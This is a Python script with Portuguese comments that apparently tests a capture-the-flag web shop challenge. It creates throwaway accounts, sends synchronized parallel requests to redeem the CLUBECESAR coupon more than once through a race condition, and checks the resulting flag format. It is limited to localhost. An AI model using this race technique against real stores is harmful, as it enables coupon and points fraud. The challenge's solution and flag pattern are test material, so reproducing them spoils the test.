#!/usr/bin/env python3
"""Protótipo de teste local de concorrência para os cupons do Cesar Market.

Usa contas de teste descartáveis; requer o site rodando em localhost.
Não modifica volumes e não depende dos scripts de ataque de outros desafios.
"""
from __future__ import annotations

import argparse
from concurrent.futures import ThreadPoolExecutor
import http.cookiejar
import json
import re
import secrets
from threading import Barrier
import urllib.error
import urllib.parse
import urllib.request


class LocalClient:
    def __init__(self, base_url: str):
        self.base_url = base_url
        self.cookies = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.cookies))
        self.csrf = ''

    def request(self, path: str, method: str = 'GET', body: dict | None = None):
        headers = {'Accept': 'application/json'}
        if method != 'GET':
            headers['X-CSRF-Token'] = self.csrf
        if body is not None:
            headers['Content-Type'] = 'application/json'
        request = urllib.request.Request(
            self.base_url + path,
            data=json.dumps(body).encode('utf-8') if body is not None else None,
            headers=headers,
            method=method,
        )
        try:
            response = self.opener.open(request, timeout=15)
        except urllib.error.HTTPError as exc:
            response = exc
        with response:
            data = json.load(response)
            status = response.status
        if isinstance(data.get('data'), dict) and data['data'].get('csrf'):
            self.csrf = data['data']['csrf']
        return status, data

    def fresh_account(self) -> None:
        code, bootstrap = self.request('/api/bootstrap')
        assert code == 200, bootstrap
        self.csrf = bootstrap['data']['csrf']
        token = secrets.token_hex(8)
        password = f'Teste-piloto-{secrets.token_urlsafe(18)}'
        code, response = self.request('/api/auth/register', 'POST', {
            'name': 'Teste de concorrencia',
            'login': f'corrida-{token}',
            'password': password,
            'password_confirmation': password,
        })
        assert code == 201, response

    def fixed_headers(self) -> dict[str, str]:
        """Copiar cookie e CSRF antes de paralelizar, sem compartilhar um CookieJar mutável."""
        return {
            'Accept': 'application/json',
            'Content-Type': 'application/json',
            'X-CSRF-Token': self.csrf,
            'Cookie': '; '.join(f'{cookie.name}={cookie.value}' for cookie in self.cookies),
        }


def parallel_attempt(base_url: str, headers: dict[str, str], count: int):
    gate = Barrier(count)
    payload = json.dumps({'code': 'CLUBECESAR'}).encode('utf-8')

    def send(_index: int):
        gate.wait(timeout=15)
        request = urllib.request.Request(
            base_url + '/api/cart/coupon', data=payload, headers=headers, method='POST'
        )
        try:
            response = urllib.request.urlopen(request, timeout=20)
        except urllib.error.HTTPError as exc:
            response = exc
        with response:
            body = response.read()
            return response.status, json.loads(body)

    with ThreadPoolExecutor(max_workers=count) as pool:
        futures = [pool.submit(send, i) for i in range(count)]
        return [future.result() for future in futures]


def main() -> None:
    parser = argparse.ArgumentParser(description='Testa o cupom CLUBECESAR em ambiente local.')
    parser.add_argument('--url', default='http://127.0.0.1:8081')
    parser.add_argument('--parallel', type=int, default=6)
    parser.add_argument('--trials', type=int, default=5)
    args = parser.parse_args()
    url = urllib.parse.urlparse(args.url)
    if url.scheme != 'http' or url.hostname not in {'localhost', '127.0.0.1', '::1'} or url.path not in {'', '/'}:
        parser.error('Apenas servidores HTTP locais são permitidos.')
    if not (2 <= args.parallel <= 12 and 1 <= args.trials <= 10):
        parser.error('Use 2 a 12 requisições paralelas e 1 a 10 rodadas.')
    base_url = args.url.rstrip('/')

    normal = LocalClient(base_url)
    normal.fresh_account()
    first_code, first = normal.request('/api/cart/coupon', 'POST', {'code': 'CLUBECESAR'})
    second_code, second = normal.request('/api/cart/coupon', 'POST', {'code': 'CLUBECESAR'})
    assert first_code == 200 and first['data']['promotion']['points_awarded'] == 100, (first_code, first)
    assert second_code == 422, (second_code, second)
    assert normal.request('/api/club/reward', 'POST', {})[0] == 403
    print('Resgate sequencial: primeira tentativa aceita (100 pontos); segunda rejeitada (422).')
    code, legacy = normal.request('/api/cart/coupon', 'POST', {'code': 'BEMVINDO10'})
    assert code == 200 and legacy['data']['coupon'] == 'BEMVINDO10', (code, legacy)
    print('Regressão: BEMVINDO10 continua funcionando.')
    cancel_code, cancelled = normal.request('/api/club/redemption', 'DELETE', {})
    assert cancel_code == 200 and cancelled['data']['cancelled_points'] == 100, cancelled
    assert cancelled['data']['campaign_points'] == 0 and cancelled['data']['redemptions'] == 0, cancelled
    retry_code, retry = normal.request('/api/cart/coupon', 'POST', {'code': 'CLUBECESAR'})
    assert retry_code == 200 and retry['data']['promotion']['points_awarded'] == 100, retry
    normal.request('/api/club/redemption', 'DELETE', {})
    print('Cancelamento: estorno de 100 pontos e novo resgate sequencial funcionando.')

    # Uma mesma conta pode repetir o teste: o cancelamento estorna os créditos,
    # sem exigir cadastro de um novo usuário a cada tentativa.
    observed = False
    client = LocalClient(base_url)
    client.fresh_account()
    for trial in range(1, args.trials + 1):
        results = parallel_attempt(base_url, client.fixed_headers(), args.parallel)
        codes = [status for status, _payload in results]
        unexpected = [status for status in codes if status not in (200, 422)]
        if unexpected:
            raise AssertionError(f'HTTP inesperados: {unexpected}; respostas: {results}')
        accepted = codes.count(200)
        rejected = codes.count(422)
        code, points = client.request('/api/club/points')
        assert code == 200, points
        status = points['data']
        assert status['redemptions'] == accepted, status
        assert status['campaign_points'] == accepted * 100, status
        assert status['reward_eligible'] == (accepted >= 2), status
        observed |= accepted > 1
        if accepted > 1:
            prize_code, prize = client.request('/api/club/reward', 'POST', {})
            assert prize_code == 200 and re.fullmatch(
                r'ESQUENTA\["corrida_promocional":"[0-9a-f]{64}"\]', prize['data']['flag']
            ), (prize_code, prize)
        print(f'Rodada {trial}: {accepted} aceitas, {rejected} rejeitadas; '
              f'{status["campaign_points"]} pontos creditados.')
        reset_code, reset = client.request('/api/club/redemption', 'DELETE', {})
        assert reset_code == 200, reset
        assert reset['data']['cancelled_points'] == accepted * 100, reset
        assert reset['data']['campaign_points'] == 0 and reset['data']['redemptions'] == 0, reset
        assert client.request('/api/club/reward', 'POST', {})[0] == 403

    if observed:
        print('CONDIÇÃO DE CORRIDA OBSERVADA: mais de um resgate aceito para a mesma conta.')
    else:
        print('Corrida não observada nestas rodadas. Isso não prova ausência da vulnerabilidade; '
              'o resultado depende do escalonamento e da configuração do servidor.')


if __name__ == '__main__':
    main()
